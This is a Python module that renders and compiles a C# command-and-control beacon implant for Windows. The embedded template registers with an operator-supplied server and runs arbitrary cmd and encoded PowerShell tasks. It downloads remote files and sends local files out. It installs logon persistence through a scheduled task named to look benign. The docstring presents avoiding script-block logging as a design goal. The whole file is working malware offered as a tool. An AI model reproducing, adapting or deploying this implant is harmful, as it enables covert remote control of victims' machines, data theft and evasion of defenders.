"""Native compiled C2 beacon generator (C# / .NET Framework csc).

Same wire protocol v2 (AES-CBC+HMAC, session/sequence AAD) and task set as
the PowerShell implant, but a single csc-compiled .exe: no interpreter on
target, no script-block logging of the payload body, trivially code-signable
with an operator cert. Builds with the in-box Framework csc or any dotnet SDK.
"""
from __future__ import annotations

import shutil
import subprocess
import time
from pathlib import Path

TEMPLATE = r"""
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.Net;
using System.Security.Cryptography;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;

internal static class SessionSync
{
    private static readonly string BaseUrl = "__URL__";
    private static readonly byte[] Psk = Hex("__PSKHEX__");
    private static double Interval = __INTERVAL__;
    private static double Jitter = __JITTER__;
    private static readonly long KillUnix = __KILLUNIX__;
    private static byte[] Key;
    private static int Sid;
    private static int Seq;
    private static bool Stop;
    private static bool LocalInterval;
    private static readonly List<string> Outbox = new List<string>();
    private static readonly string StatePath = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "session_sync.json");

    private static byte[] Hex(string h)
    {
        var b = new byte[h.Length / 2];
        for (int i = 0; i < b.Length; i++) b[i] = Convert.ToByte(h.Substring(i * 2, 2), 16);
        return b;
    }

    private static double PInv(string s, double fallback)
    {
        double v;
        return double.TryParse(s, NumberStyles.Float, CultureInfo.InvariantCulture, out v) ? v : fallback;
    }

    private static double ClampD(double v, double lo, double hi)
    {
        if (double.IsNaN(v) || double.IsInfinity(v)) return lo;
        return Math.Max(lo, Math.Min(hi, v));
    }

    private static byte[] Utf8(string s) { return Encoding.UTF8.GetBytes(s); }
    private static string FromUtf8(byte[] b) { return Encoding.UTF8.GetString(b); }
    private static string B64(byte[] b) { return Convert.ToBase64String(b); }
    private static byte[] UnB64(string s)
    {
        s = s.Replace('-', '+').Replace('_', '/');
        while (s.Length % 4 != 0) s += "=";
        return Convert.FromBase64String(s);
    }

    private static byte[][] Derive(byte[] key)
    {
        using (var enc = SHA256.Create())
        using (var mac = SHA256.Create())
        {
            var e = enc.ComputeHash(Concat(key, Utf8("|segf-v2-enc")));
            var m = mac.ComputeHash(Concat(key, Utf8("|segf-v2-mac")));
            return new[] { e, m };
        }
    }

    private static byte[] Concat(params byte[][] parts)
    {
        int n = 0; foreach (var p in parts) n += p.Length;
        var r = new byte[n]; int o = 0;
        foreach (var p in parts) { Buffer.BlockCopy(p, 0, r, o, p.Length); o += p.Length; }
        return r;
    }

    private static string V2Encrypt(byte[] key, byte[] plain, byte[] aad)
    {
        var keys = Derive(key);
        using (var aes = Aes.Create())
        {
            aes.Key = keys[0]; aes.Mode = CipherMode.CBC; aes.Padding = PaddingMode.PKCS7;
            aes.GenerateIV();
            byte[] ct;
            using (var enc = aes.CreateEncryptor())
                ct = enc.TransformFinalBlock(plain, 0, plain.Length);
            using (var h = new HMACSHA256(keys[1]))
            {
                var tag = h.ComputeHash(Concat(aad, aes.IV, ct));
                return B64(Concat(new byte[] { 2 }, aes.IV, ct, tag));
            }
        }
    }

    private static byte[] V2Decrypt(byte[] key, byte[] blob, byte[] aad)
    {
        if (blob.Length < 65 || blob[0] != 2) throw new Exception("bad v2 frame");
        var iv = new byte[16]; Buffer.BlockCopy(blob, 1, iv, 0, 16);
        int ctLen = blob.Length - 1 - 16 - 32;
        var ct = new byte[ctLen]; Buffer.BlockCopy(blob, 17, ct, 0, ctLen);
        var tag = new byte[32]; Buffer.BlockCopy(blob, blob.Length - 32, tag, 0, 32);
        var keys = Derive(key);
        byte[] expect;
        using (var h = new HMACSHA256(keys[1]))
            expect = h.ComputeHash(Concat(aad, iv, ct));
        bool ok = expect.Length == tag.Length;
        if (ok) { int d = 0; for (int i = 0; i < tag.Length; i++) d |= expect[i] ^ tag[i]; ok = d == 0; }
        if (!ok) throw new Exception("v2 MAC verification failed");
        using (var aes = Aes.Create())
        {
            aes.Key = keys[0]; aes.IV = iv; aes.Mode = CipherMode.CBC; aes.Padding = PaddingMode.PKCS7;
            using (var dec = aes.CreateDecryptor())
                return dec.TransformFinalBlock(ct, 0, ct.Length);
        }
    }

    private static string JsonEscape(string s)
    {
        var sb = new StringBuilder();
        foreach (char c in s)
        {
            switch (c)
            {
                case '"': sb.Append("\\\""); break;
                case '\\': sb.Append("\\\\"); break;
                case '\n': sb.Append("\\n"); break;
                case '\r': sb.Append("\\r"); break;
                case '\t': sb.Append("\\t"); break;
                default:
                    if (c < 0x20) sb.Append("\\u").Append(((int)c).ToString("x4"));
                    else sb.Append(c);
                    break;
            }
        }
        return sb.ToString();
    }

    private static string JsonString(string s) { return "\"" + JsonEscape(s) + "\""; }

    private static string PostJson(string path, string body)
    {
        ServicePointManager.SecurityProtocol |= SecurityProtocolType.Tls12;
        var req = (HttpWebRequest)WebRequest.Create(BaseUrl.TrimEnd('/') + path);
        req.Method = "POST";
        req.ContentType = "application/json";
        req.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";
        req.Proxy = WebRequest.DefaultWebProxy;
        var bytes = Utf8(body);
        req.ContentLength = bytes.Length;
        using (var s = req.GetRequestStream()) s.Write(bytes, 0, bytes.Length);
        using (var resp = (HttpWebResponse)req.GetResponse())
        using (var rd = new StreamReader(resp.GetResponseStream()))
            return rd.ReadToEnd();
    }

    private static bool KillReached()
    {
        if (KillUnix <= 0) return false;
        long now = (long)(DateTime.UtcNow - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalSeconds;
        return now >= KillUnix;
    }

    private static void SaveState()
    {
        try
        {
            var ob = new List<string>();
            foreach (var e in Outbox) ob.Add("\"" + B64(Utf8(e)) + "\"");
            var json = "{\"sid\":" + Sid + ",\"seq\":" + Seq + ",\"key\":\"" + B64(Key) +
                       "\",\"outbox\":[" + string.Join(",", ob.ToArray()) + "]}";
            string tmp = StatePath + ".tmp";
            File.WriteAllText(tmp, json);
            if (File.Exists(StatePath)) File.Replace(tmp, StatePath, null);
            else File.Move(tmp, StatePath);
        }
        catch { }
    }

    private static bool LoadState()
    {
        try
        {
            if (!File.Exists(StatePath)) return false;
            var txt = File.ReadAllText(StatePath);
            var mSid = Regex.Match(txt, "\"sid\"\\s*:\\s*(\\d+)");
            var mSeq = Regex.Match(txt, "\"seq\"\\s*:\\s*(\\d+)");
            var mKey = Regex.Match(txt, "\"key\"\\s*:\\s*\"([^\"]+)\"");
            if (!mSid.Success || !mSeq.Success || !mKey.Success) return false;
            Sid = int.Parse(mSid.Groups[1].Value);
            Seq = int.Parse(mSeq.Groups[1].Value);
            if (Sid <= 0 || Seq < 0) return false;
            Key = UnB64(mKey.Groups[1].Value);
            Outbox.Clear();
            var mOut = Regex.Match(txt, "\"outbox\"\\s*:\\s*\\[(.*)\\]\\s*\\}", RegexOptions.Singleline);
            if (mOut.Success)
            {
                foreach (Match mm in Regex.Matches(mOut.Groups[1].Value, "\"([A-Za-z0-9+/=]+)\""))
                {
                    try { Outbox.Add(FromUtf8(UnB64(mm.Groups[1].Value))); } catch { }
                }
            }
            return Key.Length == 32;
        }
        catch { return false; }
    }

    private static void Register()
    {
        byte[] freshKey = new byte[32];
        using (var rng = RandomNumberGenerator.Create()) rng.GetBytes(freshKey);
        Key = freshKey;
        string host = Environment.MachineName;
        string user = Environment.UserName;
        long ts = (long)(DateTime.UtcNow - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalSeconds;
        var payload = "{\"host\":\"" + JsonEscape(host) + "\",\"user\":\"" + JsonEscape(user) +
                      "\",\"hostname\":\"" + JsonEscape(host) + "\",\"key\":\"" + B64(Key) +
                      "\",\"nonce\":\"" + Guid.NewGuid().ToString("N").Substring(0, 16) +
                      "\",\"ts\":" + ts + "}";
        string frame = V2Encrypt(Psk, Utf8(payload), Utf8("segf|register"));
        string resp = PostJson("/api/v1/register", "{\"r\":" + JsonString(frame) + "}");
        var m = Regex.Match(resp, "\"sid\"\\s*:\\s*(\\d+)");
        if (!m.Success) throw new Exception("registration failed: " + resp.Substring(0, Math.Min(120, resp.Length)));
        Sid = int.Parse(m.Groups[1].Value);
        Seq = 0;
        Outbox.Clear();
        SaveState();
    }

    private static string RunCapture(string file, string args)
    {
        var psi = new ProcessStartInfo(file, args);
        psi.UseShellExecute = false; psi.RedirectStandardOutput = true; psi.RedirectStandardError = true;
        psi.CreateNoWindow = true;
        using (var p = Process.Start(psi))
        {
            // Read both streams concurrently: sequential reads deadlock when
            // the child fills the stderr pipe. Reader threads are .NET 4.0-safe.
            string outText = "", errText = "";
            var tOut = new Thread(() => { try { outText = p.StandardOutput.ReadToEnd(); } catch { } });
            var tErr = new Thread(() => { try { errText = p.StandardError.ReadToEnd(); } catch { } });
            tOut.IsBackground = true; tErr.IsBackground = true;
            tOut.Start(); tErr.Start();
            if (!p.WaitForExit(120000))
            {
                try { p.Kill(); } catch { }
            }
            p.WaitForExit();
            tOut.Join(5000); tErr.Join(5000);
            string all = (outText + errText).Trim();
            return all.Length == 0 ? "[no output]" : Truncate(all);
        }
    }

    private static string Truncate(string s)
    {
        return s.Length > 12000 ? s.Substring(0, 12000) : s;
    }

    private static string ExecuteTask(string cmd)
    {
        string c = (cmd ?? "").Trim();
        try
        {
            if (c == "sysinfo")
            {
                string os = Environment.OSVersion.VersionString;
                return "{\"host\":" + JsonString(Environment.MachineName) + ",\"user\":" + JsonString(Environment.UserName) +
                       ",\"os\":" + JsonString(os) + ",\"cwd\":" + JsonString(Directory.GetCurrentDirectory()) +
                       ",\"pid\":" + Process.GetCurrentProcess().Id + "}";
            }
            var mSleep = Regex.Match(c, "^sleep\\s+([0-9.]+)");
            if (mSleep.Success) { Interval = ClampD(PInv(mSleep.Groups[1].Value, Interval), 0.0, 86400.0); LocalInterval = true; return "interval set to " + Interval; }
            var mJit = Regex.Match(c, "^jitter\\s+([0-9.]+)");
            if (mJit.Success)
            {
                double j = PInv(mJit.Groups[1].Value, Jitter);
                Jitter = ClampD(j, 0.0, 0.9);
                return "jitter set to " + Jitter;
            }
            if (c == "exit") { Stop = true; return "[exit requested]"; }
            var mDown = Regex.Match(c, "^download\\s+(\\S+)\\s+(.+)$");
            if (mDown.Success)
            {
                using (var wc = new WebClient()) { wc.Proxy = WebRequest.DefaultWebProxy; wc.DownloadFile(mDown.Groups[1].Value, mDown.Groups[2].Value.Trim()); }
                return "downloaded " + mDown.Groups[1].Value + " -> " + mDown.Groups[2].Value.Trim();
            }
            var mUp = Regex.Match(c, "^upload\\s+(.+)$");
            if (mUp.Success)
            {
                var bytes = File.ReadAllBytes(mUp.Groups[1].Value.Trim());
                if (bytes.Length > 15000) { var t = new byte[15000]; Buffer.BlockCopy(bytes, 0, t, 0, 15000); bytes = t; }
                return Convert.ToBase64String(bytes);
            }
            var mPersist = Regex.Match(c, "^persist\\s+(on|off)$");
            if (mPersist.Success)
            {
                if (mPersist.Groups[1].Value == "off")
                {
                    RunCapture("schtasks.exe", "/Delete /TN SessionSync /F");
                    return "persistence removed";
                }
                string dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "Microsoft");
                Directory.CreateDirectory(dir);
                string dest = Path.Combine(dir, "session-sync.exe");
                string self = Process.GetCurrentProcess().MainModule.FileName;
                File.Copy(self, dest, true);
                string tr = "\"" + dest + "\"";
                RunCapture("schtasks.exe", "/Create /TN SessionSync /TR " + tr + " /SC ONLOGON /RL LIMITED /F");
                return "persistence installed (" + dest + ")";
            }
            var mPs = Regex.Match(c, "^ps\\s+([A-Za-z0-9+/=]+)$");
            if (mPs.Success)
            {
                return RunCapture("powershell.exe", "-NoProfile -EncodedCommand " + mPs.Groups[1].Value);
            }
            return RunCapture("cmd.exe", "/c " + c);
        }
        catch (Exception ex)
        {
            return "[execution error: " + ex.Message + "]";
        }
    }

    private static List<KeyValuePair<int, string>> ParseTasks(string json)
    {
        var tasks = new List<KeyValuePair<int, string>>();
        var rx = new Regex("\"id\"\\s*:\\s*(\\d+)\\s*,\\s*\"cmd\"\\s*:\\s*\"");
        foreach (Match m in rx.Matches(json))
        {
            int start = m.Index + m.Length;
            var sb = new StringBuilder();
            for (int i = start; i < json.Length; i++)
            {
                char ch = json[i];
                if (ch == '\\' && i + 1 < json.Length)
                {
                    char n = json[++i];
                    if (n == 'n') sb.Append('\n');
                    else if (n == 'r') sb.Append('\r');
                    else if (n == 't') sb.Append('\t');
                    else if (n == 'u' && i + 4 < json.Length) { sb.Append((char)Convert.ToInt32(json.Substring(i + 1, 4), 16)); i += 4; }
                    else sb.Append(n);
                }
                else if (ch == '"') break;
                else sb.Append(ch);
            }
            tasks.Add(new KeyValuePair<int, string>(int.Parse(m.Groups[1].Value), sb.ToString()));
        }
        return tasks;
    }

    private static string BeaconOnce(bool retried = false)
    {
        if (KillReached()) throw new Exception("kill date reached");
        string aadText = "segf|" + Sid + "|" + Seq;
        var pending = new List<string>(Outbox);
        string outputs = "{\"outputs\":[" + string.Join(",", pending.ToArray()) + "]}";
        string sealedOut = V2Encrypt(Key, Utf8(outputs), Utf8(aadText));
        string body = "{\"s\":" + Sid + ",\"q\":" + Seq + ",\"o\":" + JsonString(sealedOut) + "}";
        string resp;
        try { resp = PostJson("/api/v1/beacon", body); }
        catch (WebException we)
        {
            var hr = we.Response as HttpWebResponse;
            int code = hr != null ? (int)hr.StatusCode : 0;
            if ((code == 404 || code == 409) && !retried)
            {
                // Session lost (404) or sequence desync (409): re-register once,
                // preserving queued outputs for the new session.
                var saved = new List<string>(Outbox);
                try { File.Delete(StatePath); } catch { }
                Register();
                Outbox.Clear(); Outbox.AddRange(saved);
                return BeaconOnce(true);
            }
            throw;
        }
        var mD = Regex.Match(resp, "\"d\"\\s*:\\s*\"([^\"]+)\"");
        if (!mD.Success) throw new Exception("bad beacon response");
        string plain = FromUtf8(V2Decrypt(Key, UnB64(mD.Groups[1].Value), Utf8(aadText)));
        var mInt = Regex.Match(plain, "\"interval\"\\s*:\\s*([0-9.]+)");
        double newInterval = Interval;
        if (mInt.Success) newInterval = ClampD(PInv(mInt.Groups[1].Value, Interval), 0.0, 86400.0);
        if (pending.Count > 0 && Outbox.Count >= pending.Count)
            Outbox.RemoveRange(0, pending.Count);
        Seq++;
        if (!LocalInterval && mInt.Success) Interval = newInterval;
        SaveState();
        foreach (var task in ParseTasks(plain))
        {
            if (KillReached()) { SaveState(); throw new Exception("kill date reached"); }
            string outText = ExecuteTask(task.Value);
            Outbox.Add("{\"task_id\":" + task.Key + ",\"output\":" + JsonString(outText) + "}");
            if (Stop) break;
        }
        SaveState();
        return plain;
    }

    public static int Main(string[] args)
    {
        bool once = false;
        foreach (var a in args) if (a == "--once") once = true;
        try
        {
            if (!LoadState()) Register();
            if (once)
            {
                string payload = BeaconOnce();
                Console.WriteLine("SID=" + Sid);
                Console.WriteLine(payload);
                return 0;
            }
            var rng = new Random();
            while (!Stop)
            {
                if (KillReached()) break;
                try { BeaconOnce(); } catch { }
                if (Stop) break;
                double wait = ClampD(Interval * (1.0 + (rng.NextDouble() * 2.0 - 1.0) * Jitter), 0.0, 86400.0);
                if (wait < 1.0) wait = 1.0;
                Thread.Sleep((int)(wait * 1000));
            }
            return 0;
        }
        catch (Exception ex)
        {
            Console.Error.WriteLine("[session-sync] " + ex.Message);
            return 1;
        }
    }
}
"""


def _norm_psk(psk: str | bytes) -> bytes:
    """32-byte PSK: raw bytes pass through, anything else derives via psk_from
    semantics (SHA-256) so generator and server always agree."""
    if isinstance(psk, str):
        from .protocol import psk_from

        return psk_from(psk)
    raw = bytes(psk)
    if len(raw) == 32:
        return raw
    import hashlib

    return hashlib.sha256(raw).digest()


def _cs_escape(value: str) -> str:
    out = []
    for ch in value:
        if ch == "\\":
            out.append("\\\\")
        elif ch == '"':
            out.append('\\"')
        elif ord(ch) < 0x20:
            out.append(f"\\u{ord(ch):04x}")
        else:
            out.append(ch)
    return "".join(out)


def render_cs_beacon(url: str, psk: str | bytes, *, interval: float = 60,
                     jitter: float = 0.35, kill_hours: float = 0) -> str:
    import math
    import re as _re
    import urllib.parse as _up

    parsed = _up.urlsplit(url or "")
    if parsed.scheme not in ("http", "https") or not parsed.netloc:
        raise ValueError(f"beacon URL must be an absolute http(s) URL: {url!r}")
    interval = float(interval)
    jitter = float(jitter)
    kill_hours = float(kill_hours)
    if not math.isfinite(interval) or not (0 < interval <= 86400):
        raise ValueError(f"interval must be finite and within (0, 86400], got {interval!r}")
    if not math.isfinite(jitter) or not (0 <= jitter <= 0.9):
        raise ValueError(f"jitter must be finite and within [0, 0.9], got {jitter!r}")
    if not math.isfinite(kill_hours) or kill_hours < 0:
        raise ValueError(f"kill_hours must be finite and >= 0, got {kill_hours!r}")
    kill_unix = int(time.time() + kill_hours * 3600) if kill_hours else 0
    values = {
        "__URL__": _cs_escape(url.rstrip("/")),
        "__PSKHEX__": _norm_psk(psk).hex(),
        "__INTERVAL__": repr(interval),
        "__JITTER__": repr(jitter),
        "__KILLUNIX__": str(kill_unix),
    }
    # Single pass: substituted values are never re-scanned for placeholders.
    return _re.sub(r"__URL__|__PSKHEX__|__INTERVAL__|__JITTER__|__KILLUNIX__",
                   lambda m: values[m.group(0)], TEMPLATE)


def write_cs_beacon(out: str | Path, url: str, psk: str | bytes, *, interval: float = 60,
                    jitter: float = 0.35, kill_hours: float = 0) -> Path:
    p = Path(out)
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(render_cs_beacon(url, psk, interval=interval, jitter=jitter,
                                  kill_hours=kill_hours), encoding="utf-8")
    return p


def find_csc() -> str | None:
    found = shutil.which("csc")
    if found:
        return found
    import os as _os

    windir = Path(_os.environ.get("WINDIR", "C:/Windows"))
    for base in (windir / "Microsoft.NET" / "Framework64" / "v4.0.30319" / "csc.exe",
                 windir / "Microsoft.NET" / "Framework" / "v4.0.30319" / "csc.exe"):
        if base.exists():
            return str(base)
    return None


def compile_cs_beacon(source: str | Path, out_exe: str | Path, *, csc: str | None = None) -> Path:
    compiler = csc or find_csc()
    if not compiler:
        raise RuntimeError("no C# compiler found (install .NET Framework csc or the dotnet SDK)")
    exe = Path(out_exe)
    exe.parent.mkdir(parents=True, exist_ok=True)
    r = subprocess.run([compiler, "/nologo", "/optimize+", "/out:" + str(exe), str(source)],
                       capture_output=True, text=True, timeout=300)
    if r.returncode != 0:
        raise RuntimeError(f"csc failed ({r.returncode}): {(r.stdout + r.stderr)[:2000]}")
    return exe
